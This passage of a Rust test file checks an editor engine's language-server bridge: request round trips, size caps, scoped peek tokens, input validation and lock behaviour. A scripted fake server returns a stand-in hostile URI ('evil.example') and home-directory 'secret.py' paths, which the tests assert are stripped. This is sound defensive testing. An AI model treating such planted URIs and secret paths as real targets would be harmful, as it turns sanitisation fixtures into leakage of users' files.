    assert_eq!(out.status, OK);
    let servers = out.json();
    let pyright = servers
        .as_array()
        .unwrap()
        .iter()
        .find(|s| s["server"] == "pyright")
        .unwrap()
        .clone();
    assert_eq!(pyright["displayName"], "Pyright");
    assert_eq!(pyright["languages"], json!(["python"]));
    assert_eq!(pyright["clients"][0]["client"], client);
    assert_eq!(pyright["clients"][0]["state"]["state"], "ready");
    assert_eq!(
        servers.as_array().unwrap().len(),
        senko_code_engine::lsp::configs().len()
    );

    let out = send(LSP_LOG, fx.project.id, 0, json!({"client": client}));
    assert_eq!(out.status, OK);
    assert!(out.json()["text"].is_string());
    assert_eq!(
        send(LSP_STOP, fx.project.id, 0, json!({"client": client})).status,
        OK
    );
    lsp_events_until(fx.project.id, |e| {
        e["type"] == "state" && e["client"] == client && e["state"]["state"] == "stopped"
    });
    assert_no_seed(&seen, "the language-server answers");
}

/// Without `SE_CONFIGURE`'s stateDir, plan, start, sync-and-restart and peek are
/// `notConfigured` and nothing connects.
#[cfg(feature = "test-hooks")]
#[test]
fn lsp_start_on_machine_needs_configure() {
    let _g = serial();
    let fx = LspFx::new(&basic_script());
    let plan = fx.plan()["plan"].clone();
    fx.server.clear_events();
    senko_code_bridge::__unconfigure();
    let mut restart = fx.start_input(&plan);
    restart["client"] = json!(1);
    for (action, input) in [
        (LSP_PLAN, fx.target()),
        (LSP_START, fx.start_input(&plan)),
        (LSP_SYNC_RESTART, restart),
    ] {
        let out = send(action, fx.project.id, 0, input);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("notConfigured")),
            "{action}"
        );
    }
    assert!(fx.server.events().is_empty(), "{:?}", fx.server.events());
    assert!(fx.server_lines().is_empty());
}

/// `SE_LSP_REQUEST` (67) round trip: the answer comes as a `result` event, shaped: a position
/// past the line is clamped, text cut at 64 KiB, a project file named by its path, a file
/// outside the project only by a token and its name, a refused URI dropped, an answer over
/// 2 MiB failed; a stale revision is `SE_STALE`. `SE_LSP_PEEK` (72) reads only by a token of
/// that client's answer; a made-up token, another client's, another project's and a stopped
/// client's are refused.
#[test]
fn lsp_request_round_trip_caps_clamps_and_peeks() {
    let _g = serial();
    let home_placeholder = "@HOME@";
    let at = |line: u32, col: u32| json!({"line": line, "character": col});
    let range = |a: Value, b: Value| json!({"start": a, "end": b});
    let big_items: Vec<Value> = (0..2500)
        .map(|n| json!({"label": format!("{n}{}", "x".repeat(1100))}))
        .collect();
    let script = json!({"capabilities": basic_capabilities(), "on": {
        "textDocument/definition": {"result": [
            {"uri": "{{uri}}", "range": range(at(0, 999), at(40, 0))},
            {"uri": format!("file://{home_placeholder}/lib/dep.py"), "range": range(at(3, 1), at(3, 4)),
                "data": format!("file://{home_placeholder}/secret.py"), "x": format!("{home_placeholder}/secret.py")},
            {"uri": "https://evil.example/x.py", "range": range(at(0, 0), at(0, 0))},
        ]},
        "textDocument/hover": {"result": {"contents": "h".repeat(100 << 10), "range": range(at(1, 200), at(1, 300))}},
        "textDocument/completion": {"result": {"isIncomplete": false, "items": big_items}},
        "textDocument/codeAction": {"result": [{"title": "Fix it", "kind": "quickfix",
            "data": {"uri": format!("file://{home_placeholder}/secret.py")},
            "command": {"title": "Run", "command": "fake.fix", "arguments": [format!("{home_placeholder}/secret.py")]},
            "diagnostics": [{"message": "m", "range": range(at(0, 0), at(0, 1)),
                "codeDescription": {"href": format!("file://{home_placeholder}/secret.py")}}]}]},
        "codeAction/resolve": {"result": {"title": "Fixed", "kind": "quickfix"}},
    }});
    let mut script = script;
    script["capabilities"]["codeActionProvider"] = json!({"resolveProvider": true});
    let fx = LspFx::new(&json!({}));
    let home = fx.home().display().to_string();
    let script: Value =
        serde_json::from_str(&script.to_string().replace(home_placeholder, &home)).unwrap();
    fx.install(&script);
    fs::create_dir_all(fx.home().join("lib")).unwrap();
    fs::write(fx.home().join("lib/dep.py"), "def dep(): pass\n").unwrap();
    let (buffer, revision) = fx.project.open("a.py");
    let client = fx.start();
    let end = Instant::now() + LSP_LONG;
    while !fx.record_has("textDocument/didOpen") {
        assert!(Instant::now() < end, "never opened");
        send(LSP_WAIT, fx.project.id, 0, json!({"timeoutMs": 50}));
    }

    let ticket = lsp_request(&fx, buffer, revision, json!("definition"));
    let event = lsp_answer(fx.project.id, ticket);
    assert_eq!(event["type"], "result", "{event}");
    assert_eq!(event["client"], client);
    assert_eq!(event["revision"], revision);
    let text = event.to_string();
    assert!(
        !text.contains(&home) && !text.contains("file:") && !text.contains("evil"),
        "{text}"
    );
    assert_eq!(event["result"]["truncated"], false);
    let locations = event["result"]["locations"].as_array().unwrap();
    assert_eq!(locations.len(), 2, "{locations:?}");
    assert_eq!(locations[0]["path"], "a.py");
    assert_eq!(
        locations[0]["range"],
        range(at(0, 3), at(2, 0)),
        "clamped into \"pri\\nsecond line\\n\""
    );
    let keys = |l: &Value| -> Vec<String> {
        let mut k: Vec<String> = l.as_object().unwrap().keys().cloned().collect();
        k.sort();
        k
    };
    assert_eq!(keys(&locations[0]), ["path", "preview", "range"]);
    assert_eq!(keys(&locations[1]), ["external", "name", "range"]);
    assert_eq!(locations[1]["name"], "dep.py");
    let token = locations[1]["external"].as_str().unwrap().to_string();
    assert_eq!(token.len(), 32);

    let ticket = lsp_request(&fx, buffer, revision, json!("hover"));
    let hover = lsp_answer(fx.project.id, ticket);
    assert_eq!(hover["type"], "result", "{hover}");
    // Task 5a: hover is parts, never Markdown; its text is cut at 64 KiB.
    assert_eq!(
        hover["result"]["parts"][0]["text"].as_str().unwrap().len(),
        64 << 10
    );
    assert!(hover["result"].get("markdown").is_none());
    assert!(hover["result"].get("text").is_none());
    assert_eq!(hover["result"]["range"], range(at(1, 11), at(1, 11)));

    // Task 5a: a list that would pass the 2 MiB answer cap is cut there (incomplete), with its
    // display text cut at 1 KiB; never failed.
    let ticket = lsp_request(&fx, buffer, revision, json!("completion"));
    let completion = lsp_answer(fx.project.id, ticket);
    assert_eq!(completion["type"], "result", "{}", completion["reason"]);
    let result = &completion["result"];
    assert_eq!(result["incomplete"], true);
    let items = result["items"].as_array().unwrap();
    assert!(items.len() > 100 && items.len() < 2000, "{}", items.len());
    assert!(items[0]["label"].as_str().unwrap().len() <= 1024);
    assert_eq!(items[0]["insert"].as_str().unwrap().len(), 1101);
    assert!(result.to_string().len() <= 2 << 20);

    // A code action: its command, arguments, data and diagnostics stay in the engine behind
    // `action`, which a resolve hands back; the server gets its own value unchanged.
    let ask = json!({"codeActions": {"end": {"line": 0, "col": 2}, "only": []}});
    let ticket = lsp_request(&fx, buffer, revision, ask);
    let actions = lsp_answer(fx.project.id, ticket);
    assert_eq!(actions["type"], "result", "{actions}");
    assert!(!actions.to_string().contains(&home), "{actions}");
    let action = &actions["result"][0];
    // Task 9a: no command crosses at all; it is resolved by handle (the server resolves).
    assert_eq!(keys(action), ["action", "kind", "title"]);
    let handle = action["action"].as_str().unwrap().to_string();
    let ticket = lsp_request(
        &fx,
        buffer,
        revision,
        json!({"codeActionResolve": {"handle": handle}}),
    );
    let resolved = lsp_answer(fx.project.id, ticket);
    assert_eq!(resolved["result"]["title"], "Fixed", "{resolved}");
    assert_eq!(resolved["result"]["unavailable"], "noEdit", "{resolved}");
    let record = fs::read_to_string(fx.home().join("record.jsonl")).unwrap();
    let sent = record
        .lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .find(|r| r["dir"] == "in" && r["message"]["method"] == "codeAction/resolve")
        .unwrap();
    assert_eq!(
        sent["message"]["params"]["data"]["uri"],
        format!("file://{home}/secret.py")
    );
    for made_up in ["0".repeat(32), "x".repeat(65)] {
        let input = json!({"buffer": buffer, "revision": revision, "pos": {"line": 0, "col": 0},
            "kind": {"codeActionResolve": {"handle": made_up}}});
        let out = send(LSP_REQUEST, fx.project.id, 0, input);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("badRequest"))
        );
    }

    let input = json!({"buffer": buffer, "revision": revision + 5, "pos": {"line": 0, "col": 0}, "kind": "hover"});
    assert_eq!(send(LSP_REQUEST, fx.project.id, 0, input).status, STALE);

    // Peek: only by the token, only for this client, only while it runs.
    let before = fx.server.commands().len();
    let out = send(
        LSP_PEEK,
        fx.project.id,
        0,
        json!({"client": client, "token": token}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(
        out.json(),
        json!({"name": "dep.py", "untrustedText": "def dep(): pass\n"})
    );
    assert_eq!(fx.server.commands().len(), before + 1);
    let refused = |client: u64, project: u64, token: &str| -> (u32, Value) {
        let out = send(
            LSP_PEEK,
            project,
            0,
            json!({"client": client, "token": token}),
        );
        (out.status, out.json()["code"].clone())
    };
    let before = fx.server.commands().len();
    for made_up in [
        "0".repeat(32),
        format!("{home}/lib/dep.py"),
        format!("file://{home}/lib/dep.py"),
    ] {
        assert_eq!(
            refused(client, fx.project.id, &made_up),
            (INVALID, json!("badRequest"))
        );
    }
    let other = Project::new(&[("a.py", "x\n")]);
    assert_eq!(
        refused(client, other.id, &token),
        (INVALID, json!("noServer"))
    );
    assert_eq!(
        refused(client + 1, fx.project.id, &token),
        (INVALID, json!("noServer"))
    );
    assert_eq!(
        send(LSP_STOP, fx.project.id, 0, json!({"client": client})).status,
        OK
    );
    assert_eq!(
        refused(client, fx.project.id, &token),
        (INVALID, json!("noServer"))
    );
    assert_eq!(fx.server.commands().len(), before, "a refused peek ran");
}

/// With no running server every query action answers `noServer` and starts nothing:
/// request, diagnostics, cancel, log, stop, peek, and sync-and-restart of an unknown client.
#[test]
fn lsp_queries_without_a_server_are_no_server() {
    let _g = serial();
    let fx = LspFx::new(&basic_script());
    let plan = fx.plan()["plan"].clone();
    fx.server.clear_events();
    let (buffer, revision) = fx.project.open("a.py");
    let mut restart = fx.start_input(&plan);
    restart["client"] = json!(1);
    for (action, input) in [
        (
            LSP_REQUEST,
            json!({"buffer": buffer, "revision": revision, "pos": {"line": 0, "col": 0}, "kind": "hover"}),
        ),
        (LSP_DIAGNOSTICS, json!({})),
        (
            LSP_DIAGNOSTICS,
            json!({"path": "a.py", "minSeverity": "error"}),
        ),
        (LSP_CANCEL, json!({"ticket": 1})),
        (LSP_LOG, json!({"client": 1})),
        (LSP_STOP, json!({"client": 1})),
        (LSP_PEEK, json!({"client": 1, "token": "0".repeat(32)})),
        (LSP_SYNC_RESTART, restart),
    ] {
        let out = send(action, fx.project.id, 0, input);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("noServer")),
            "{action}"
        );
    }
    assert!(fx.server.events().is_empty(), "{:?}", fx.server.events());
    assert!(fx.server_lines().is_empty());
    let out = send(LSP_WAIT, fx.project.id, 0, json!({"timeoutMs": 0}));
    assert_eq!(out.status, OK);
    assert_eq!(out.json(), json!({"events": [], "more": false}));
}

/// `SE_LSP_WAIT` holds no lock while it sleeps, and nothing waits for a server's message
/// being parsed: typing (`SE_COMMAND`) finishes promptly while a wait sleeps on another
/// thread, and typing, a diagnostics read and a wait all finish while a parse is held.
#[cfg(feature = "test-hooks")]
#[test]
fn lsp_wait_and_a_parse_never_hold_typing() {
    let _g = serial();
    let fx = LspFx::new(&basic_script());
    let (buffer, mut revision) = fx.project.open("a.py");
    let client = fx.start();
    let project = fx.project.id;
    let stop = Arc::new(AtomicBool::new(false));
    let waiter = {
        let stop = stop.clone();
        std::thread::spawn(move || {
            while !stop.load(Ordering::Relaxed) {
                let out = send(LSP_WAIT, project, 0, json!({"timeoutMs": 1000}));
                assert_eq!(out.status, OK);
            }
        })
    };
    let typed = |revision: &mut u64| -> Duration {
        let started = Instant::now();
        let out = send(
            COMMAND,
            project,
            0,
            json!({"buffer": buffer, "revision": *revision, "selections": [caret_json(0, 0)],
                "command": {"insert": {"text": "a"}}}),
        );
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        *revision = out.json()["revision"].as_u64().unwrap();
        started.elapsed()
    };
    std::thread::sleep(Duration::from_millis(100));
    let slowest = (0..20).map(|_| typed(&mut revision)).max().unwrap();
    assert!(
        slowest < Duration::from_millis(250),
        "typing took {slowest:?}"
    );

    // A server message held in its parse.
    let hub = senko_code_bridge::__lsp_hub(project).unwrap();
    let hold = hub.__hold_next_parse();
    let ticket = {
        let input = json!({"buffer": buffer, "revision": revision, "pos": {"line": 0, "col": 0}, "kind": "hover"});
        let out = send(LSP_REQUEST, project, 0, input);
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        out.json()["ticket"].as_u64().unwrap()
    };
    assert!(hold.wait_holding(LSP_LONG), "no parse held");
    stop.store(true, Ordering::Relaxed);
    waiter.join().unwrap();
    let slowest = (0..10).map(|_| typed(&mut revision)).max().unwrap();
    assert!(
        slowest < Duration::from_millis(250),
        "typing took {slowest:?}"
    );
    for (action, input) in [
        (LSP_DIAGNOSTICS, json!({})),
        (LSP_WAIT, json!({"timeoutMs": 0})),
        (LSP_SERVERS, json!({})),
    ] {
        let started = Instant::now();
        assert_eq!(send(action, project, 0, input).status, OK, "{action}");
        assert!(
            started.elapsed() < Duration::from_millis(250),
            "{action} took {:?}",
            started.elapsed()
        );
    }
    hold.release();
    let answer = lsp_answer(project, ticket);
    assert!(
        answer["type"] == "result" || answer["type"] == "failed",
        "{answer}"
    );
    drop(hub);
    assert_eq!(
        send(LSP_STOP, project, 0, json!({"client": client})).status,
        OK
    );
}

/// Closing the project stops its server (the remote process ends); a wait under way at the
/// close and a later wait are `SE_HANDLE`.
#[test]
fn lsp_project_close_stops_the_server() {
    let _g = serial();
    let mut fx = LspFx::new(&basic_script());
    fx.start();
    let pid = *fx.pids().last().unwrap();
    assert!(lsp_alive(pid));
    let project = fx.project.id;
    let waiting =
        std::thread::spawn(move || send(LSP_WAIT, project, 0, json!({"timeoutMs": 1000})).status);
    std::thread::sleep(Duration::from_millis(100));
    assert_eq!(call(CLOSE_PROJECT, project, 0, &[]).status, OK);
    // The wait under way ends by its timeout, as SE_HANDLE: its project is gone.
    assert_eq!(waiting.join().unwrap(), HANDLE);
    let end = Instant::now() + Duration::from_secs(10);
    while lsp_alive(pid) {
        assert!(Instant::now() < end, "the server outlived its project");
        std::thread::sleep(Duration::from_millis(50));
    }
    assert_eq!(
        send(LSP_WAIT, project, 0, json!({"timeoutMs": 0})).status,
        HANDLE
    );
    // The fixture's own close finds nothing to close.
    fx.project.id = 0;
}

/// Every action checks its input: unknown fields, malformed JSON and values out of range are
/// `badRequest`; input over the cap is refused unread; project 0 or an unknown one is
/// `SE_HANDLE`; the reserved numbers (63-65, 70) answer as unknown actions.
#[test]
fn lsp_actions_check_their_input() {
    let _g = serial();
    let project = Project::new(&[("a.py", "x\n")]);
    let valid: [(u32, Value, usize); 13] = [
        (LSP_PREVIEW_EDIT, json!({"edit": "e"}), 16 << 10),
        (LSP_APPLY, json!({"preview": "p"}), 16 << 10),
        (LSP_SERVERS, json!({}), 16 << 10),
        (LSP_START, json!({}), 32 << 10),
        (LSP_STOP, json!({"client": 1}), 16 << 10),
        (LSP_WAIT, json!({"timeoutMs": 0}), 16 << 10),
        (
            LSP_REQUEST,
            json!({"buffer": 1, "revision": 0, "pos": {"line": 0, "col": 0}, "kind": "hover"}),
            16 << 10,
        ),
        (LSP_CANCEL, json!({"ticket": 1}), 16 << 10),
        (LSP_DIAGNOSTICS, json!({}), 16 << 10),
        (LSP_LOG, json!({"client": 1}), 16 << 10),
        (LSP_PEEK, json!({"client": 1, "token": "t"}), 16 << 10),
        (LSP_PLAN, json!({}), 32 << 10),
        (LSP_SYNC_RESTART, json!({}), 32 << 10),
    ];
    for (action, input, cap) in valid {
        let mut extra = input.clone();
        extra["password"] = json!("hunter2");
        let out = send(action, project.id, 0, extra);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("badRequest")),
            "{action}"
        );
        assert!(!String::from_utf8_lossy(&out.bytes).contains("hunter2"));
        let out = call(action, project.id, 0, b"{not json");
        assert_eq!(out.json()["code"], "badRequest", "{action}");
        let out = call(action, project.id, 0, &vec![b' '; cap + 1]);
        assert_eq!((out.status, out.bytes.len()), (INVALID, 0), "{action}");
        for id in [0, 9_999_999] {
            assert_eq!(
                send(action, id, 0, input.clone()).status,
                HANDLE,
                "{action}"
            );
        }
    }
    for bad in [
        json!({"timeoutMs": 1001}),
        json!({"timeoutMs": -1}),
        json!({}),
    ] {
        let out = send(LSP_WAIT, project.id, 0, bad.clone());
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }
    for bad in [
        json!({"minSeverity": "fatal"}),
        json!({"path": "x".repeat(5000)}),
    ] {
        let out = send(LSP_DIAGNOSTICS, project.id, 0, bad.clone());
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }
    for bad in [
        json!({"buffer": 1, "revision": 0, "pos": {"line": 0, "col": 0}, "kind": "teleport"}),
        json!({"buffer": 1, "revision": 0, "pos": {"line": 0}, "kind": "hover"}),
        // Task 9a: formatting takes the editor's settings, whole.
        json!({"buffer": 1, "revision": 0, "pos": {"line": 0, "col": 0}, "kind": "format"}),
        json!({"buffer": 1, "revision": 0, "pos": {"line": 0, "col": 0},
            "kind": {"format": {"tabSize": 4}}}),
        json!({"buffer": 1, "revision": 0, "pos": {"line": 0, "col": 0},
            "kind": {"format": {"tabSize": -1, "insertSpaces": true}}}),
        json!({"buffer": 1, "revision": 0, "pos": {"line": 0, "col": 0},
            "kind": {"formatRange": {"tabSize": 4, "insertSpaces": true}}}),
    ] {
        let out = send(LSP_REQUEST, project.id, 0, bad.clone());
        assert_eq!(out.json()["code"], "badRequest", "{bad}");
    }
    let out = send(
        LSP_PEEK,
        project.id,
        0,
        json!({"client": 1, "token": "t".repeat(65)}),
    );
    assert_eq!(out.json()["code"], "badRequest");
    // Task 8a: an edit or preview handle that is too long, made up, of another type, missing.
    for (action, bad) in [
        (LSP_PREVIEW_EDIT, json!({"edit": "e".repeat(65)})),
        (LSP_PREVIEW_EDIT, json!({"edit": "0".repeat(32)})),
        (LSP_PREVIEW_EDIT, json!({"edit": 7})),
        (LSP_PREVIEW_EDIT, json!({"preview": "0".repeat(32)})),
        (LSP_APPLY, json!({"preview": "p".repeat(65)})),
        (LSP_APPLY, json!({"preview": "0".repeat(32)})),
        (LSP_APPLY, json!({"edit": "0".repeat(32)})),
        (LSP_APPLY, json!({})),
    ] {
        let out = send(action, project.id, 0, bad.clone());
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("badRequest")),
            "{action} {bad}"
        );
    }
    // A buffer of no project is a handle error.
    let out = send(
        LSP_REQUEST,
        project.id,
        0,
        json!({"buffer": 9_999_999, "revision": 0, "pos": {"line": 0, "col": 0}, "kind": "hover"}),
    );
    assert_eq!(out.status, HANDLE);
    for action in LSP_RESERVED {
        for input in [json!({}), json!({"client": 1, "max": 10})] {
            let out = send(action, project.id, 0, input);
            assert_eq!((out.status, out.bytes.len()), (INVALID, 0), "{action}");
        }
    }
}

/// Starts of one project run one at a time (3a re-review m9): while a start is under way (here
/// held in the machine's login shell), a second `SE_LSP_START` or `SE_LSP_SYNC_RESTART` answers
/// `busy` at once and runs nothing; the first one still starts its server, and only one server
/// line ever runs. Once it is done the next start may go.
#[test]
fn lsp_starts_of_a_project_run_one_at_a_time() {
    let _g = serial();
    let fx = LspFx::new(&basic_script());
    let plan = fx.plan()["plan"].clone();
    // The login shell now takes two seconds (same PATH, so the plan still matches).
    fs::write(
        fx.home().join(".profile"),
        "sleep 2\nPATH=\"$HOME/tools:/usr/bin:/bin:/usr/sbin:/sbin\"\nexport PATH\n",
    )
    .unwrap();
    fx.server.clear_events();
    let project = fx.project.id;
    let input = fx.start_input(&plan);
    let first = {
        let input = input.clone();
        std::thread::spawn(move || send(LSP_START, project, 0, input))
    };
    let end = Instant::now() + LSP_LONG;
    while fx.server.events().is_empty() {
        assert!(Instant::now() < end, "the first start never connected");
        std::thread::sleep(Duration::from_millis(20));
    }
    let mut restart = input.clone();
    restart["client"] = json!(1);
    for (action, input) in [(LSP_START, input.clone()), (LSP_SYNC_RESTART, restart)] {
        let started = Instant::now();
        let out = send(action, project, 0, input);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("starting")),
            "{action}: {}",
            String::from_utf8_lossy(&out.bytes)
        );
        assert!(
            started.elapsed() < Duration::from_secs(1),
            "{action} waited"
        );
    }
    let out = first.join().unwrap();
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let client = out.json()["client"].as_u64().unwrap();
    lsp_events_until(project, |e| {
        e["type"] == "state" && e["client"] == client && e["state"]["state"] == "ready"
    });
    assert_eq!(fx.server_lines().len(), 1, "{:?}", fx.server_lines());
    // The turn is free again: a sync-and-restart of that client is not busy.
    let mut restart = fx.start_input(&plan);
    restart["client"] = json!(client);
    let out = send(LSP_SYNC_RESTART, project, 0, restart);
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let client = out.json()["client"].as_u64().unwrap();
    lsp_events_until(project, |e| {
        e["type"] == "state" && e["client"] == client && e["state"]["state"] == "ready"
    });
    assert_eq!(fx.server_lines().len(), 2);
    assert_eq!(
        send(LSP_STOP, project, 0, json!({"client": client})).status,
        OK
    );
}

/// `SE_WORD_COMPLETE` (73) and `SE_OUTLINE` (74) with no language server: their exact answers,
/// a stale revision (`SE_STALE` with the revision now), an unknown buffer, a position outside
/// the text, a binary buffer, and a language with no outline.
#[test]
fn fallback_words_and_outline_through_the_bridge() {
    let _g = serial();
    let project = Project::new(&[
        (
            "a.py",
            "class Box:\n    def open(self):\n        pass\nbo\n",
        ),
        ("b.py", "boxed_value = 1\n"),
        ("c.dat", "\0\u{1}\u{2}"),
        ("d.json", "{\"a\": 1}\n"),
    ]);
    project.open("b.py");
    let (a, revision) = project.open("a.py");
    let words = |buffer: u64, revision: u64, line: u32, col: u32| {
        send(
            WORD_COMPLETE,
            project.id,
            0,
            json!({"buffer": buffer, "revision": revision, "pos": {"line": line, "col": col}}),
        )
    };
    let out = words(a, revision, 3, 2);
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    assert_eq!(
        out.json(),
        json!({
            "prefix": "bo",
            "range": {"start": {"line": 3, "col": 0}, "end": {"line": 3, "col": 2}},
            "items": [{"label": "boxed_value"}, {"label": "Box"}],
            "incomplete": false,
        })
    );
    let out = send(
        OUTLINE,
        project.id,
        0,
        json!({"buffer": a, "revision": revision}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let at = |line: u32, character: u32| json!({"line": line, "character": character});
    let range = |a: Value, b: Value| json!({"start": a, "end": b});
    assert_eq!(
        out.json(),
        json!({
            "available": true,
            "symbols": [{
                "name": "Box", "kind": 5,
                "range": range(at(0, 0), at(2, 12)),
                "selectionRange": range(at(0, 6), at(0, 9)),
                "children": [{
                    "name": "open", "kind": 12,
                    "range": range(at(1, 4), at(2, 12)),
                    "selectionRange": range(at(1, 8), at(1, 12)),
                    "children": [],
                }],
            }],
            "truncated": false,
        })
    );

    // Stale: the revision now comes back as the result's.
    let out = send(
        COMMAND,
        project.id,
        0,
        json!({"buffer": a, "revision": revision, "selections": [caret_json(3, 2)],
            "command": {"insert": {"text": "x"}}}),
    );
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
    let now = out.json()["revision"].as_u64().unwrap();
    assert_ne!(now, revision);
    let out = words(a, revision, 3, 2);
    assert_eq!(
        (out.status, out.revision, out.json()["code"].as_str()),
        (STALE, now, Some("stale"))
    );
    let out = send(
        OUTLINE,
        project.id,
        0,
        json!({"buffer": a, "revision": revision}),
    );
    assert_eq!((out.status, out.revision), (STALE, now));
    let revision = now;
    let out = words(9_999_999, 0, 0, 0);
    assert_eq!(
        (out.status, out.json()["code"].as_str()),
        (HANDLE, Some("noBuffer"))
    );
    let out = words(a, revision, 40, 0);
    assert_eq!(out.json()["code"], "outOfRange");
    let (bin, bin_revision) = project.open("c.dat");
    let out = words(bin, bin_revision, 0, 0);
    assert_eq!(out.json()["code"], "binary");
    let out = send(
        OUTLINE,
        project.id,
        0,
        json!({"buffer": bin, "revision": bin_revision}),
    );
    assert_eq!(out.json()["code"], "binary");
    let (json_buffer, json_revision) = project.open("d.json");
    let out = send(
        OUTLINE,
        project.id,
        0,
        json!({"buffer": json_buffer, "revision": json_revision}),
    );
    assert_eq!(
        out.json(),
        json!({"available": false, "symbols": [], "truncated": false})
    );
}

/// Both fallback actions check their input like every other: unknown fields (never echoed),
/// malformed JSON, missing or negative values are `badRequest`; input over 16 KiB is refused
/// unread; project 0 or an unknown one is `SE_HANDLE`.
#[test]
fn fallback_actions_check_their_input() {
    let _g = serial();
    let project = Project::new(&[("a.py", "x\n")]);
    let (a, _) = project.open("a.py");
    for (action, input) in [
        (
            WORD_COMPLETE,
            json!({"buffer": a, "revision": 0, "pos": {"line": 0, "col": 0}}),
        ),
        (OUTLINE, json!({"buffer": a, "revision": 0})),
    ] {
        assert_eq!(send(action, project.id, 0, input.clone()).status, OK);
        let mut extra = input.clone();
        extra["password"] = json!("hunter2");
        let out = send(action, project.id, 0, extra);
        assert_eq!(
            (out.status, out.json()["code"].as_str()),
            (INVALID, Some("badRequest")),
            "{action}"
        );
        assert!(!String::from_utf8_lossy(&out.bytes).contains("hunter2"));
        for bad in [b"{not json".to_vec(), b"{}".to_vec(), b"[]".to_vec()] {
            let out = call(action, project.id, 0, &bad);
            assert_eq!(out.json()["code"], "badRequest", "{action}");
        }
        let mut negative = input.clone();
        negative["revision"] = json!(-1);
        assert_eq!(
            send(action, project.id, 0, negative).json()["code"],
            "badRequest"
        );
        let out = call(action, project.id, 0, &vec![b' '; (16 << 10) + 1]);
        assert_eq!((out.status, out.bytes.len()), (INVALID, 0), "{action}");
        for id in [0, 9_999_999] {
            assert_eq!(
                send(action, id, 0, input.clone()).status,
                HANDLE,
                "{action}"
            );
        }
    }
    let out = send(
        WORD_COMPLETE,
        project.id,
        0,
        json!({"buffer": a, "revision": 0, "pos": {"line": 0}}),
    );
    assert_eq!(out.json()["code"], "badRequest");
}

/// Fallback work never makes typing wait: outlines of a 3 MiB file run back to back on another
/// thread while keystrokes go to the same project; each keystroke answers well inside 250 ms.
#[test]
fn fallback_never_holds_typing() {
    let _g = serial();
    let big: String = (0..60_000)
        .map(|n| format!("def function_{n}(x):\n    return x + {n}\n\n"))
        .collect();
    assert!(big.len() > 2 << 20 && big.len() < 4 << 20);
    let project = Project::new(&[("big.py", &big), ("a.py", "x\n")]);
    let (big_buffer, big_revision) = project.open("big.py");
    let (a, mut revision) = project.open("a.py");
    let id = project.id;
    let stop = Arc::new(AtomicBool::new(false));
    let worker = {
        let stop = stop.clone();
        std::thread::spawn(move || {
            let mut runs = 0;
            while !stop.load(Ordering::Relaxed) {
                let out = send(
                    OUTLINE,
                    id,
                    0,
                    json!({"buffer": big_buffer, "revision": big_revision}),
                );
                assert_eq!(out.status, OK);
                let out = send(
                    WORD_COMPLETE,
                    id,
                    0,
                    json!({"buffer": big_buffer, "revision": big_revision,
                        "pos": {"line": 3, "col": 6}}),
                );
                assert_eq!(out.status, OK);
                runs += 1;
            }
            runs
        })
    };
    std::thread::sleep(Duration::from_millis(50));
    let mut slowest = Duration::ZERO;
    for _ in 0..20 {
        let started = Instant::now();
        let out = send(
            COMMAND,
            id,
            0,
            json!({"buffer": a, "revision": revision, "selections": [caret_json(0, 0)],
                "command": {"insert": {"text": "a"}}}),
        );
        assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
        revision = out.json()["revision"].as_u64().unwrap();
        slowest = slowest.max(started.elapsed());
        std::thread::sleep(Duration::from_millis(20));
    }
    stop.store(true, Ordering::Relaxed);
    assert!(worker.join().unwrap() > 0);
    assert!(
        slowest < Duration::from_millis(250),
        "typing took {slowest:?}"
    );
}

/// 4a/5a review m6: one outline of a project at a time. While one parses a large file, a
/// second answers "busy" at once; afterwards outlines run again.
#[test]
fn outlines_of_a_project_run_one_at_a_time() {
    let _g = serial();
    let big: String = (0..90_000)
        .map(|n| format!("def function_{n}(x):\n    return x + {n}\n\n"))
        .collect();
    assert!(big.len() < 4 << 20);
    let project = Project::new(&[("big.py", &big), ("a.py", "def a():\n    pass\n")]);
    let (big_buffer, big_revision) = project.open("big.py");
    let (a, a_revision) = project.open("a.py");
    let id = project.id;
    let first = std::thread::spawn(move || {
        loop {
            let out = send(
                OUTLINE,
                id,
                0,
                json!({"buffer": big_buffer, "revision": big_revision}),
            );
            if out.status != INVALID {
                return out.status;
            }
        }
    });
    std::thread::sleep(Duration::from_millis(20));
    let mut busy = false;
    let end = Instant::now() + Duration::from_secs(10);
    while !first.is_finished() && Instant::now() < end {
        let started = Instant::now();
        let out = send(OUTLINE, id, 0, json!({"buffer": a, "revision": a_revision}));
        if out.status == INVALID {
            assert_eq!(
                out.json()["code"],
                "busy",
                "{}",
                String::from_utf8_lossy(&out.bytes)
            );
            assert!(started.elapsed() < Duration::from_millis(250));
            busy = true;
            break;
        }
        assert_eq!(out.status, OK);
    }
    assert_eq!(first.join().unwrap(), OK);
    assert!(busy, "no second outline ran while the first parsed");
    let out = send(OUTLINE, id, 0, json!({"buffer": a, "revision": a_revision}));
    assert_eq!(out.status, OK, "{}", String::from_utf8_lossy(&out.bytes));
}

/// Task 8a through the bridge: a rename's edit crosses only as a handle; SE_LSP_PREVIEW_EDIT
/// shows both files; SE_LSP_APPLY edits the open buffer (its host id in the answer) and writes
/// the closed file. Handles are single use; typing in the open file between the preview and the
/// apply makes the apply `stale` with nothing written; a stopped server's edits are gone.
#[test]
fn lsp_rename_previews_and_applies_through_the_bridge() {
    let _g = serial();
    let mut caps = basic_capabilities();
